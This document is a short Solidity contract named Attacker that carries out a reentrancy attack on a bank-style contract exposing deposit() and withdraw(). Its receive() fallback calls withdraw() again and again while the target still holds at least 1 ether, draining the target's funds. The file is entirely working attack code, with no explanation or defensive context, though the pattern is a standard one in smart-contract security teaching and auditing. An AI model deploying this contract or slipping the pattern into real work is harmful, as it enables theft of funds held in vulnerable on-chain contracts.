pragma solidity ^0.8.0;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

contract Attacker {
    IBank public bank;

    constructor(address _bank) {
        bank = IBank(_bank);
    }

    receive() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdraw();
        }
    }

    function attack() external payable {
        bank.deposit{value: 1 ether}();
        bank.withdraw();
    }
}
